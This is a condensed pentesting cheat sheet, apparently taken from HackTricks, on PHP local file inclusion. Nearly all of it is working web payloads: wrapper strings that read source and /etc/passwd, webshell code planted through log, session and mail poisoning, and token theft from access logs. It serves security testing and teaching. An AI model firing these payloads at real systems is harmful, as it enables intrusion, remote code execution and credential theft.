# HackTricks - File Inclusion / LFI (wrappers, log poisoning, LFI->RCE)
Source: https://hacktricks.wiki/en/pentesting-web/file-inclusion/
Scraped: 2026-11-29 (main page distilled from the saved scrape)

## LFI vs path traversal
Path traversal = read a file via a controlled path. LFI = that path reaches an `include()/require()` sink, so the file is EXECUTED (PHP). RFI = include a REMOTE URL (needs `allow_url_include=On`, rare). LFI is the path to RCE.

## Where it hides - top LFI/traversal params (fuzz these)
`?file= ?page= ?include= ?inc= ?path= ?dir= ?cat= ?doc= ?document= ?folder= ?root= ?pg= ?template= ?view= ?content= ?action= ?board= ?download= ?prefix= ?lang= ?mod= ?conf= ?locate= ?show= ?site= ?type= ?layout=`. Wordlist: SecLists/Fuzzing/LFI.

## Language quirks
- **Python `os.path.join(base, user)`**: if `user` is an ABSOLUTE path, the base is discarded -> `os.path.join(cwd,"public","/etc/passwd")` = `/etc/passwd` (intended behavior). So an absolute path bypasses a "join to a safe base" defense.
- **Java**: asking for a DIRECTORY returns a directory LISTING (other languages don't).

## PHP wrappers (the LFI toolkit)
- **`php://filter`** - read source WITHOUT executing (defeats "it just includes"): `php://filter/convert.base64-encode/resource=/etc/passwd` -> base64 of the file (also `zlib.deflate|convert.base64-encode` to compress). Primary SOURCE-DISCLOSURE primitive. Case-insensitive (`PhP://`).
- **`data://`** - inline code (needs `allow_url_include=On`): `data://text/plain;base64,PD9waHA...` (base64 of `<?php system($_GET['cmd']);?>`), or `data://text/plain,<?php phpinfo();?>`.
- **`expect://`** - direct command exec (needs the expect extension): `expect://id`.
- **`php://input`** - include the POST body as code: `?page=php://input` + POST body `<?php system('id'); ?>`.
- **`phar://`** - a crafted `.phar` (stub `<?php __HALT_COMPILER(); system("ls"); ?>`) executes on include; also triggers PHAR-metadata DESERIALIZATION on ANY file op (`file_get_contents/fopen/file_exists/md5_file/filesize/getimagesize`) even when PHP isn't executed (cross-ref insecure-deserialization skill).
- **`zip://`** - include a PHP shell inside an uploaded zip: `zip://path/to/upload.zip%23rce.php` (`%23` = `#`).
- **PHP filter-chain LFI2RCE** - abuse `convert.iconv.*` filter chains to make `php://filter` GENERATE arbitrary bytes from nothing, turning a READ-ONLY LFI into RCE with NO writable file needed (loknop gist / Synacktiv `php_filter_chains_oracle_exploit`). The key modern technique when log/session poisoning is unavailable.

## LFI -> RCE escalation routes (when the include executes)
1. **Log poisoning** - inject PHP into a log the server writes, then include it. Access log via `User-Agent: <?php system($_GET['c']);?>` then `?page=/var/log/apache2/access.log` (or `/var/log/nginx/access.log`, `/var/log/httpd/access_log`). Error log, SSH auth.log, mail log also work.
2. **Access-log TOKEN THEFT** - apps that pass `?token=`/`AuthenticationToken`/`sid`/`access_token` in the URL get them logged; read the access log via LFI, grep the token, replay it -> auth bypass (no code exec needed). Decode if the read is base64.
3. **`/proc/self/environ`** - reflected `User-Agent` lands in environ: `?page=../../../proc/self/environ` + `User-Agent: <?=phpinfo();?>`.
4. **`/proc/<PID>/fd/<FD>`** - upload many shells, brute-force PID+FD to include one.
5. **PHP session poisoning** - sessions stored at `/var/lib/php5/sess_<PHPSESSID>` (or `/var/lib/php/sessions/`). Get a controllable value into the session, then include the sess file.
6. **Mail poisoning** - send mail to `user@localhost` with a PHP payload, include `/var/mail/<user>` or `/var/spool/mail/<user>`.
7. **Uploaded-file inclusion** - inject `<?php system($_GET['c']);?>` into image/doc metadata (keeps it a valid file), then include the stored path (cross-ref file-upload skill).

## Lesson / pattern
Traversal gives READ; LFI gives EXECUTE. For read-only: `php://filter` dumps source/secrets; for RCE: log/session/environ/mail poisoning, or the no-file php-filter-chain. Always try `php://filter/convert.base64-encode/resource=index.php` first to leak source and find the next pivot.
